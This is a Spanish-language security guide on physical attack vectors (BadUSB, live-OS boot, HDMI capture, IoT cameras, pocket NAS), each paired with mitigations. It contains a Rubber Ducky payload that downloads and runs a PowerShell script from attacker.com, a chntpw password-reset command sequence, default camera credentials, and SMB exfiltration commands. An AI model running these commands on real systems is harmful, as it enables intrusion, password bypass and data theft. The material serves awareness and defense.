# 🔌 5 Periféricos y Vectores Físicos de Acceso

---

## 1. Dispositivos de Emulación HID — BadUSB

### ¿Qué es?
Un **BadUSB** es un dispositivo USB que se hace pasar por un teclado o mouse (HID - Human Interface Device) ante el sistema operativo. Microcontroladores como Rubber Ducky, Digispark o Arduino Pro Micro se programan para escribir comandos automáticamente al conectarse.

### ¿Cómo se accede?
1. El atacante programa el dispositivo con un payload (ej: abrir PowerShell y ejecutar comandos)
2. Conecta el USB al equipo objetivo físicamente (o lo deja conectado en un lugar accesible)
3. El SO lo reconoce como teclado legítimo (no requiere drivers especiales)
4. El script se ejecuta en segundos antes de que el usuario note algo

### Ejemplo de payload (Rubber Ducky):
```
DELAY 1000
GUI r
DELAY 500
STRING powershell -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString('http://attacker.com/payload.ps1')"
ENTER
```

### Mitigación
- Deshabilitar puertos USB en BIOS/UEFI para usuarios no autorizados
- Políticas de grupo (GPO) para bloquear dispositivos HID no aprobados
- Usar soluciones de control de dispositivos (USB Guard en Linux)
- Concientización: no conectar USB desconocidos

---

## 2. Unidades de CD/DVD Externas USB

### ¿Qué es?
Unidades ópticas externas que se conectan por USB. El vector de ataque principal es el **arranque desde medio externo (Bootable Live OS)**.

### ¿Cómo se accede?
1. Grabar un SO Live (Kali Linux, Tails, Ubuntu) en un DVD
2. Reiniciar el equipo con el DVD insertado
3. Configurar BIOS/UEFI para arrancar desde DVD (o acceder al Boot Menu)
4. El SO Live tiene acceso directo al disco duro sin pasar por el sistema de archivos del SO instalado
5. Con herramientas como `chntpw` se puede resetear contraseñas de Windows

```bash
# En Kali Live, montar disco duro de Windows y resetear contraseña
mount /dev/sda1 /mnt
cd /mnt/Windows/System32/config
chntpw -u Administrator SAM
```

### Mitigación
- Habilitar Secure Boot en UEFI
- Proteger BIOS/UEFI con contraseña
- Deshabilitar arranque desde dispositivos externos
- Cifrar el disco duro con BitLocker o LUKS

---

## 3. Tarjetas de Captura de Video HDMI

### ¿Qué es?
Dispositivos que se interponen entre la fuente de video (PC, cámara) y el monitor, capturando la señal HDMI en tiempo real. Ejemplos: Elgato HD60, AVerMedia, dispositivos chinos sin marca.

### ¿Cómo se accede?
1. Insertar la tarjeta de captura entre el cable HDMI del equipo y el monitor
2. Conectar la tarjeta a otro dispositivo (laptop del atacante) por USB
3. La tarjeta transmite todo lo que aparece en pantalla al atacante
4. El usuario no nota nada ya que el monitor sigue funcionando normalmente
5. Se puede capturar: contraseñas escritas, documentos, sesiones de navegación

### Vector avanzado (HDMI Sniffing)
Algunos dispositivos permiten captura pasiva sin alterar la señal HDMI visible al usuario.

### Mitigación
- Revisión física periódica de los cables del equipo
- Usar monitores con cable de seguridad o en ubicaciones restringidas
- Implementar HDCP (High-bandwidth Digital Content Protection) donde sea posible
- Políticas de escritorio limpio en entornos corporativos

---

## 4. Dispositivos IoT / Cámaras de Seguridad Ethernet

### ¿Qué es?
Cámaras IP y dispositivos IoT conectados a la red corporativa/doméstica. Marcas como Hikvision, Dahua, TP-Link Tapo son comunes en Ecuador y América Latina.

### ¿Cómo se accede?
1. Escanear la red con `nmap` para identificar dispositivos en puertos 80, 8080, 554 (RTSP), 37777
2. Intentar credenciales por defecto: `admin/admin`, `admin/12345`, `admin/`(vacío)
3. Acceder al panel de administración web del dispositivo
4. Desde el firmware, muchas cámaras permiten ejecutar comandos del sistema
5. Herramientas como **Shodan** indexan miles de cámaras expuestas a internet

```bash
# Buscar en Shodan
# shodan search 'Hikvision-Webs country:EC'

# Acceder al stream RTSP
vlc rtsp://admin:12345@192.168.1.x:554/stream1
```

### Mitigación
- Cambiar credenciales por defecto en todos los dispositivos IoT
- Aislar dispositivos IoT en una VLAN separada
- Actualizar firmware regularmente
- Deshabilitar acceso remoto si no es necesario

---

## 5. Dispositivos de Almacenamiento NAS de Bolsillo

### ¿Qué es?
Pequeños dispositivos NAS (Network Attached Storage) portátiles como el GL.iNet, Pwnagotchi, o simples adaptadores USB-Ethernet con almacenamiento. Un atacante puede conectarlo a la red local físicamente.

### ¿Cómo se accede?
1. Conectar el NAS de bolsillo a un puerto de red libre (switch, toma de pared)
2. El dispositivo obtiene IP por DHCP y queda integrado en la red interna
3. Puede actuar como servidor de archivos SMB para recibir datos exfiltrados
4. Combinado con BadUSB: el BadUSB copia archivos al NAS de bolsillo conectado a la red
5. El atacante recoge el dispositivo físicamente o accede remotamente a través de un túnel

```bash
# Exfiltración automática vía SMB desde Windows (ejecutado por BadUSB)
# net use Z: \\192.168.1.x\share /user:attacker pass123
# xcopy C:\Users\%USERNAME%\Documents Z:\ /E /Q
```

### Mitigación
- Implementar control de acceso a la red (NAC / 802.1X)
- Deshabilitar puertos de switch no utilizados
- Monitorear la red para detectar nuevos dispositivos (DHCP snooping)
- Segmentación de red estricta
